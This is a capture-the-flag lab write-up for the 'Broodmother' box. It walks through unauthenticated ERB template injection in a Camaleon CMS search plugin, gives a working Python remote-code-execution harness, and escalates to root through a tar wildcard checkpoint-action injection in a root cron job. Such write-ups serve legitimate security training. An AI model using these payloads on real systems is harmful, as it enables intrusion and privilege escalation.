![cover](images/broodmother/cover.jpg)

## Overview

<strong>Difficulty:</strong> Medium | <strong>OS:</strong> Linux | <strong>Points:</strong> 50

Broodmother is a Camaleon CMS box on a single HTTP port. The corporate CMS answers on the main vhost and a staff search panel answers on panel.broodmother.ulfr. A plugin planted in the host app evaluates ERB inside the live search query, so one unauthenticated curl loop gives code execution as camaleon. Then a root cron job tars a writable upload directory with a bare wildcard. The route to root is template evaluation followed by a tar option injection. No interactive shell is needed at any point.

![Broodmother on the NestCon platform](images/broodmother/platform_page.png)

## Recon

Full port scan first.

```bash
# Nmap 7.98 scan initiated Sun Dec 13 15:11:47 2026 as: nmap -Pn -p- --min-rate 2000 -T4 -oN nmap_full.txt 10.10.99.226
Warning: 10.10.99.226 giving up on port because retransmission cap hit (6).
Nmap scan report for 10.10.99.226
Host is up (0.21s latency).
Not shown: 65412 closed tcp ports (conn-refused), 122 filtered tcp ports (no-response)
PORT   STATE SERVICE
80/tcp open  http

# Nmap done at Sun Dec 13 15:12:39 2026 -- 1 IP address (1 host up) scanned in 51.49 seconds
```

Only port 80 answers. We mapped broodmother.ulfr and panel.broodmother.ulfr to the IP in /etc/hosts and checked what each vhost serves.

```bash
$ curl -s -i http://10.10.99.226/ | head -6
HTTP/1.1 200 OK
Server: nginx
Content-Type: text/html; charset=utf-8

$ curl -s -H "Host: panel.broodmother.ulfr" http://10.10.99.226/ | grep -o "<title>[^<]*"
<title>Broodmother Technologies</title>
```

The main site is the Camaleon CMS. The panel is a staff skin over the same application. Directory hunting on the panel surfaced the search endpoint.

```bash
$ curl -s -H "Host: panel.broodmother.ulfr" http://10.10.99.226/ajax
$ curl -s -H "Host: panel.broodmother.ulfr" "http://10.10.99.226/ajax?s=test"
<p>No results found for test</p>
```

The endpoint takes a search term and echoes it into a result paragraph. That is worth a closer look.

![the Broodmother CMS home page](images/broodmother/cms_home_browser.png)

![nmap and the ajax search endpoint](images/broodmother/t1_recon.png)

## The planted plugin

The /ajax route is not stock Camaleon. The installed cama_live_search gem is clean. The copy in the host app is not. Diffing the two shows an extra on_ajax handler in the host tree at /opt/broodmother/cms/app/apps/plugins/cama_live_search/cama_live_search_helper.rb. The handler interpolates the search term into a string, and Camaleon renders that string through ERB:

```bash
def cama_live_search_on_ajax(r)
  return unless params[:s].present?

  query = params[:s].to_s
  posts = current_site.the_posts.where("title LIKE ?", "%#{query}%").limit(10)

  items = posts.map do |post|
    "<li><a href='#{post.the_url}'>#{post.title}</a></li>"
  end.join

  if items.present?
    r[:render_text] = "<ul class='search-results'>#{items}</ul><p>#{posts.size} results for #{query}</p>"
  else
    r[:render_text] = "<p>No results found for #{query}</p>"   # sink
  end
end
```

Two details matter. The evaluation happens in the branch where the query matches no post title. Send a term that matches a title and the other branch renders and the request 500s, which is a decoy. The no-match branch echoes the raw query into a string that goes through ERB, so ERB tags in the search term execute. The endpoint is unauthenticated, which makes the whole box reachable with curl alone.

## Foothold: ERB in the search term

The arithmetic probe settles it. This is a plain GET with the term URL encoded, and the Host header selects the panel vhost.

```bash
$ curl -g -s -H "Host: panel.broodmother.ulfr" "http://10.10.99.226/ajax?s=%3C%25%3D7*7%25%3E"
<p>No results found for 49</p>
```

7*7 came back as 49. That is Ruby ERB execution. Rails 7.1 HTML escapes the output of <%= %>, so plain command output comes back escaped, but backticks inside the expression still run and their output rides the same reflection.

![the panel returning 49 for the ERB probe](images/broodmother/ssti_49_browser.png)

## RCE as camaleon

The harness wraps a command in backticks between ERB tags, sends it to /ajax, and pulls the reflection out of the no-match paragraph. It sets the panel Host header itself.

```bash
#!/usr/bin/env python3
import sys, html, urllib.request, urllib.parse
IP = sys.argv[1] if len(sys.argv) > 1 else "10.10.97.62"
cmd = sys.argv[-1]
bt = "%60"
payload = "%3C%25%3D" + bt + urllib.parse.quote(cmd, safe="") + bt + "%25%3E"
url = f"http://{IP}/ajax?s=" + payload
req = urllib.request.Request(url, headers={"Host": "panel.broodmother.ulfr"})
try:
    body = urllib.request.urlopen(req, timeout=30).read().decode(errors="replace")
except Exception as e:
    print("ERR:", e); sys.exit(1)
m = body.split("No results found for ", 1)
out = html.unescape(m[1].replace("</p>", "")) if len(m) > 1 else body
print(out)
```

```bash
$ python3 erbrce.py 10.10.99.226 "id"
uid=1000(camaleon) gid=1000(camaleon) groups=1000(camaleon)
$ python3 erbrce.py 10.10.99.226 "cat /home/camaleon/user.txt"
nestcon{broodmother_user_72c56380322b}
```

<strong>Download:</strong> [erbrce.py](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/broodmother/erbrce.py)

We have command execution as the application user. The user flag is readable from camaleon's home directory.

![command output reflected in the panel](images/broodmother/rce_id_browser.png)

![id and the user flag through the ERB harness](images/broodmother/t2_user.png)

## Enumeration: a root tar job

As camaleon we read the cron table and the scripts it points at.

```bash
$ python3 erbrce.py 10.10.99.226 "grep backup /etc/crontab"
*/2 * * * * root /opt/backups/site_backup.sh
$ python3 erbrce.py 10.10.99.226 "cat /opt/backups/site_backup.sh"
#!/bin/bash
cd /opt/broodmother/cms/public/media
tar czf /opt/backups/media_backup.tar.gz *
```

The job runs as root every two minutes. It cds into the CMS media upload directory and tars a bare asterisk. That directory belongs to camaleon, so we can drop files in it, and GNU tar reads some filenames as options.

## Privilege escalation: tar wildcard

Two option-shaped filenames flip the tar command. --checkpoint=1 turns on checkpoints, and --checkpoint-action=exec=sh x.sh runs x.sh at the first checkpoint. The script copies the root flag somewhere we can read it.

```bash
$ python3 erbrce.py 10.10.99.226 'cd /opt/broodmother/cms/public/media; printf "#!/bin/sh\ncat /root/root.txt > /tmp/rf\nchmod 644 /tmp/rf\n" > x.sh; touch -- --checkpoint=1 "--checkpoint-action=exec=sh x.sh"; ls -la'
-rw-r--r-- 1 camaleon camaleon  0 Dec 13 15:14 --checkpoint-action=exec=sh x.sh
-rw-r--r-- 1 camaleon camaleon  0 Dec 13 15:14 --checkpoint=1
-rw-r--r-- 1 camaleon camaleon 57 Dec 13 15:14 x.sh
```

<strong>Download:</strong> [x.sh](https://raw.githubusercontent.com/1nt1m4cy/CTFs/main/Nestcon/poc/broodmother/x.sh)

The harness gives one shell per call, so the planting steps went in one compound command. We waited for the next two minute tick.

```bash
$ python3 erbrce.py 10.10.99.226 "cat /tmp/rf"
nestcon{broodmother_root_1342b8d94eba}
```

![the wildcard files and the root flag](images/broodmother/t3_root.png)

## Flags

```bash
user  nestcon{broodmother_user_72c56380322b}
root  nestcon{broodmother_root_1342b8d94eba}
```

Cleanup is removing x.sh and the two option-looking names from the media directory. The cron job is stock and keeps running.

## Attack chain

```bash
Nmap --> 80/tcp only
  |
  v
panel.broodmother.ulfr --> /ajax?s=test reflects the term
  |
  v
planted Camaleon host plugin (gem diff) --> no-match branch renders through ERB
  |
  v
<%= 7*7 %> --> 49 --> ERB evaluation confirmed
  |
  v
<%= `cmd` %> via erbrce.py --> RCE as camaleon --> user flag
  |
  v
/etc/crontab: root tar czf ... * every 2 minutes in writable media dir
  |
  v
--checkpoint=1 + --checkpoint-action=exec=sh x.sh
  |
  v
x.sh runs as root --> /tmp/rf --> root flag

```
